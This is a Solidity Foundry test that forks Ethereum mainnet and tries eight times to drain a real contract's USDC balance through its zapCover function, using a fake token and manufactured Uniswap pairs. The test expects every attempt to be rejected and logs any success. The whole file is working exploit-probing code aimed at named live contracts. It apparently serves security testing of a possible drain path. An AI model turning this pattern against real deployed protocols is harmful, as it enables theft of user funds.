// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;
interface Vm { function createSelectFork(string calldata,uint256) external returns(uint256); function prank(address) external; function envString(string calldata) external view returns(string memory); }
interface IERC20 { function balanceOf(address) external view returns(uint256); function transfer(address,uint256) external returns(bool); function approve(address,uint256) external returns(bool); }
interface IUniV2Factory { function createPair(address,address) external returns(address); }
interface IUniV2Pair is IERC20 { function mint(address) external returns(uint256); function burn(address) external returns(uint256,uint256); }
interface IArrival {
    struct PoolAllocationRequest { uint40 poolId; bool skip; uint256 coverAmountInAsset; }
    function zapCover(bytes32,bytes memory,PoolAllocationRequest[] memory) external;
}
contract ATKToken4 {
    uint8 public decimals=18; uint256 public totalSupply; mapping(address=>uint256) public balanceOf; mapping(address=>mapping(address=>uint256)) public allowance;
    function mint(address to,uint256 a) external { totalSupply+=a; balanceOf[to]+=a; }
    function transfer(address to,uint256 a) external returns(bool){ require(balanceOf[msg.sender]>=a,"bal"); balanceOf[msg.sender]-=a; balanceOf[to]+=a; return true; }
    function approve(address s,uint256 a) external returns(bool){ allowance[msg.sender][s]=a; return true; }
    function transferFrom(address f,address t,uint256 a) external returns(bool){ require(balanceOf[f]>=a,"bal"); require(allowance[f][msg.sender]>=a,"allow"); allowance[f][msg.sender]-=a; balanceOf[f]-=a; balanceOf[t]+=a; return true; }
}
contract BrightRejectAll {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    address constant USDC=0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
    address constant WNXM=0x0d438F3b5175Bebc262bF23753C1E53d03432bDE;
    address constant FACTORY=0x5C69bEe701ef814a2B6a3EDD4B1652CB9cc5aA6f;
    address constant ARRIVAL=0xA051854e145aDB9260CEC885333d9916135C6bA6;
    address constant USDC_WETH_PAIR=0xB4e16d0168e52d35CaCD2c6185b44281Ec28C9Dc;
    address constant WNXM_WETH_PAIR=0x23bFf8ca20AAc06EFDf23cEe3B8ae296A30Dfd27;
    event log_named_uint(string key,uint256 val);
    event log_named_bytes(string key,bytes val);
    function setUp() public { vm.createSelectFork(vm.envString("BRIGHT_RPC"),26739852); }
    function testAllPool22Reject() public {
        uint256 arrivalBefore=IERC20(USDC).balanceOf(ARRIVAL);
        vm.prank(USDC_WETH_PAIR); IERC20(USDC).transfer(address(this),14_000_001);
        vm.prank(WNXM_WETH_PAIR); IERC20(WNXM).transfer(address(this),3);
        ATKToken4 atk=new ATKToken4(); atk.mint(address(this),10**30);
        IUniV2Factory f=IUniV2Factory(FACTORY);
        address p1=f.createPair(USDC,address(atk)); address p2=f.createPair(address(atk),WNXM);
        IERC20(USDC).transfer(p1,14_000_000); atk.transfer(p1,1e18); IUniV2Pair(p1).mint(address(this));
        atk.transfer(p2,1e18); IERC20(WNXM).transfer(p2,3); IUniV2Pair(p2).mint(address(this));
        address[] memory path=new address[](1); path[0]=address(atk);
        uint24[] memory fees=new uint24[](0);
        bytes memory swapData=abi.encode(path,fees,"V2",uint256(1e18),USDC,uint256(1),uint256(arrivalBefore),uint256(arrivalBefore));
        bytes32[8] memory guids=[
            bytes32(0x0e33C2c4162587229A8041C378Cbc36fC5Ec649326e4bc39757f0fc9735c91f1),
            bytes32(0x08ecd63cffe306b3b2a7a1c6e1b03fa2c6ce50dd3f888b8f6f1c5faf43d62d00),
            bytes32(0xcba736b4b131368830c7a8783a9fca6b45b4a41847211ea220d9618d07dc2fd7),
            bytes32(0xb0165201281b4fc6e7235b779b3b448d6e49d46bde779151dd0da9b4aa5d8c56),
            bytes32(0x230717d9d0d4c99cc09a28129701b7156e2c7c8ed9cc20e42f4379800d5a66cc),
            bytes32(0x218f1c02b2940ebe3da80e663748b193998e665ef812d2c2aac71c3388843dd8),
            bytes32(0x4ddfd95c709501b4165e0f3e3b2f715eed8e9556710ffe3d21d615d3ad319328),
            bytes32(0xf4580dfa4b6f56ffa499192103c139c6fd87249cd5e9a48dd0976fef270e4618)
        ];
        uint256[8] memory allocs=[uint256(1000133544),1000133544,1000500603,1000210255,1600347881,1000250961,2000020614,2000154384];
        for(uint i=0;i<8;i++){
            IArrival.PoolAllocationRequest[] memory alloc=new IArrival.PoolAllocationRequest[](1);
            alloc[0]=IArrival.PoolAllocationRequest(22,false,allocs[i]);
            try IArrival(ARRIVAL).zapCover(guids[i],swapData,alloc) {
                emit log_named_uint("UNEXPECTED_SUCCESS_index",i);
            } catch (bytes memory err) {
                emit log_named_uint("reject_index",i);
                emit log_named_bytes("revert",err);
            }
        }
    }
}
